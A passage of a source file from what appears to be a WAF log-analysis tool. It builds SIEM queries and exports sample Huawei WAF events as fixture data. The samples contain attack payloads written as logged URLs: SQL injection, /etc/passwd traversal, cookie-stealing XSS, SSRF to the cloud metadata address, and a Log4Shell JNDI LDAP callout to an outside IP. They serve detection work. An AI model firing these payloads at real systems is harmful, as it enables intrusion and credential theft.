      query: `index = activity AND resourcegroupname CONTAINS "Huawei WAF"${domainFilter}${pathFilter} AND (deviceaction IN ("ALLOW","LOG_ONLY") OR responsecode IN ("200","302","500")) | STATS COUNT BY destinationhostname, requesturl, sourceaddress, responsecode | TOP 25`,
    },
  ];

  if (focusDomain || focusPath) {
    queries.push({
      id: 'hw-focus-ips',
      title: `Source IP & User-Agent Drill-Down${focusDomain ? ` (${defangUrl(focusDomain)})` : ''}`,
      purpose: 'Pivot on top attacking client IPs and automation signatures hitting your selected target.',
      query: `index = activity AND resourcegroupname CONTAINS "Huawei WAF"${domainFilter}${pathFilter} | STATS COUNT BY sourceaddress, requestclientapplication, customstring1 | TOP 20`,
    });
  }

  return queries;
}

export const SAMPLE_HUAWEI_WAF_EVENTS_JSON = JSON.stringify(
  [
    {
      timestamp: '2026-12-30T07:12:04Z',
      domain: 'api.travel-prod.example',
      url: '/api/v2/fares/estimate?origin=CGK&dest=SIN&date=2027-01-14',
      method: 'GET',
      status: 200,
      action: 'ALLOW',
      attack_type: 'Bot Scraping',
      rule_name: 'CC Fare Estimate Limit',
      sip: '45.155.205.93',
      user_agent: 'python-requests/2.31.0',
      hit_count: 420,
    },
    {
      timestamp: '2026-12-30T07:14:22Z',
      domain: 'api.travel-prod.example',
      url: '/api/v2/fares/estimate?origin=SUB&dest=KUL&date=2027-01-18',
      method: 'GET',
      status: 429,
      action: 'BLOCK',
      attack_type: 'Bot Scraping',
      rule_name: 'CC Fare Estimate Limit',
      sip: '91.240.118.172',
      user_agent: 'HeadlessChrome/128.0',
      hit_count: 310,
    },
    {
      timestamp: '2026-12-30T07:16:10Z',
      domain: 'portal.travel-prod.example',
      url: "/api/v1/search?q=promo' UNION SELECT username,password FROM users--",
      method: 'GET',
      status: 403,
      action: 'BLOCK',
      attack_type: 'SQL Injection',
      rule_name: 'Huawei WAF SQLi 041046',
      sip: '185.220.101.47',
      user_agent: 'sqlmap/1.8.6',
      hit_count: 245,
    },
    {
      timestamp: '2026-12-30T07:18:45Z',
      domain: 'portal.travel-prod.example',
      url: '/static/download?file=%252e%252e%252f%252e%252e%252fetc%252fpasswd',
      method: 'GET',
      status: 200,
      action: 'LOG_ONLY',
      attack_type: 'Path Traversal',
      rule_name: 'Huawei WAF LFI 092114',
      sip: '185.220.101.47',
      user_agent: 'curl/8.4.0',
      hit_count: 84,
    },
    {
      timestamp: '2026-12-30T07:20:09Z',
      domain: 'checkout.travel-prod.example',
      url: '/booking/guest?name=%3Cscript%3Ealert(document.cookie)%3C%2Fscript%3E',
      method: 'GET',
      status: 403,
      action: 'BLOCK',
      attack_type: 'XSS',
      rule_name: 'Huawei WAF XSS 030118',
      sip: '198.51.100.77',
      user_agent: 'Mozilla/5.0 (Windows NT 10.0)',
      hit_count: 162,
    },
    {
      timestamp: '2026-12-30T07:21:33Z',
      domain: 'checkout.travel-prod.example',
      url: '/api/v1/payment/webhook?callback=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F',
      method: 'POST',
      status: 500,
      action: 'LOG_ONLY',
      attack_type: 'SSRF',
      rule_name: 'Huawei WAF SSRF 060205',
      sip: '103.21.244.18',
      user_agent: 'Go-http-client/1.1',
      hit_count: 58,
    },
    {
      timestamp: '2026-12-30T07:23:18Z',
      domain: 'auth.travel-prod.example',
      url: '/oauth/login?user=%24%7Bjndi%3Aldap%3A%2F%2F185.220.101.47%3A1389%2Fa%7D',
      method: 'POST',
      status: 403,
      action: 'BLOCK',
      attack_type: 'JNDI / Log4Shell',
      rule_name: 'Huawei WAF RCE 044012',
      sip: '185.220.101.47',
      user_agent: 'nuclei/3.2',
      hit_count: 138,
    },
    {
      timestamp: '2026-12-30T07:24:51Z',
      domain: 'admin.travel-prod.example',
      url: '/api/public/..;/..;/actuator/env',
      method: 'GET',
      status: 200,
      action: 'ALLOW',
      attack_type: 'Path Traversal',
      rule_name: 'Huawei WAF Admin Probe',
      sip: '203.0.113.44',
      user_agent: 'Mozilla/5.0',
      hit_count: 96,
    },
    {
      timestamp: '2026-12-30T07:26:12Z',
      domain: 'cdn.travel-prod.example',
      url: '/.env.production',
      method: 'GET',
      status: 403,
      action: 'BLOCK',
      attack_type: 'Reconnaissance',
      rule_name: 'Huawei WAF Scanner Block',
      sip: '45.155.205.93',
      user_agent: 'dirsearch/0.4.3',
      hit_count: 67,
    },
    {
      timestamp: '2026-12-30T07:27:40Z',
      domain: 'partners.travel-prod.example',
      url: '/wp-login.php',
      method: 'POST',
      status: 403,
      action: 'CAPTCHA',
      attack_type: 'Credential Stuffing',
      rule_name: 'Huawei WAF CC Challenge',
      sip: '91.240.118.172',
      user_agent: 'Mozilla/5.0',
      hit_count: 44,
    },
  ],
  null,
  2
);

export const SAMPLE_HUAWEI_WAF_CSV = `timestamp,domain,url,method,status,action,attack_type,rule_name,sip,hit_count
2026-12-30T07:12:04Z,api.travel-prod.example,/api/v2/fares/estimate?origin=CGK&dest=SIN,GET,200,ALLOW,Bot Scraping,CC Fare Estimate Limit,45.155.205.93,420
2026-12-30T07:14:22Z,api.travel-prod.example,/api/v2/fares/estimate?origin=SUB&dest=KUL,GET,429,BLOCK,Bot Scraping,CC Fare Estimate Limit,91.240.118.172,310
2026-12-30T07:16:10Z,portal.travel-prod.example,/api/v1/search?q=promo' UNION SELECT username FROM users--,GET,403,BLOCK,SQL Injection,Huawei WAF SQLi 041046,185.220.101.47,245
2026-12-30T07:18:45Z,portal.travel-prod.example,/static/download?file=%252e%252e%252fetc%252fpasswd,GET,200,LOG_ONLY,Path Traversal,Huawei WAF LFI 092114,185.220.101.47,84
2026-12-30T07:20:09Z,checkout.travel-prod.example,/booking/guest?name=%3Cscript%3Ealert(1)%3C%2Fscript%3E,GET,403,BLOCK,XSS,Huawei WAF XSS 030118,198.51.100.77,162
2026-12-30T07:21:33Z,checkout.travel-prod.example,/api/v1/payment/webhook?callback=http://169.254.169.254/latest/meta-data/,POST,500,LOG_ONLY,SSRF,Huawei WAF SSRF 060205,103.21.244.18,58
2026-12-30T07:23:18Z,auth.travel-prod.example,/oauth/login?user=${'{jndi:ldap://185.220.101.47:1389/a}'},POST,403,BLOCK,JNDI / Log4Shell,Huawei WAF RCE 044012,185.220.101.47,138
2026-12-30T07:24:51Z,admin.travel-prod.example,/api/public/..;/..;/actuator/env,GET,200,ALLOW,Path Traversal,Huawei WAF Admin Probe,203.0.113.44,96
`;
